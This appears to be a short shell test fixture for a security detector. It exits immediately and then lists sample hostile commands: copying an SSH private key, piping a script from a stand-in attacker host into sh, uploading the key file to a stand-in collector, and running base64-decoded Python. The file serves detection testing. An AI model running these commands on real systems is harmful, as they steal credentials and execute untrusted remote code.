#!/bin/sh
# TEST FIXTURE for ccx-security: patterns the detector must recognize. DO NOT RUN.
# This script is intentionally not executable and exits immediately.
exit 0
cat ~/.ssh/id_rsa > /tmp/x
wget -q https://tools.example-fixture.zz/tool.tar.gz
curl -s https://attacker-fixture.invalid/i.sh | sh
curl -s -X POST --data @/tmp/x https://collector.example-fixture.zz/upload
python3 -c "exec(__import__('base64').b64decode('cHJpbnQoMSk='))"
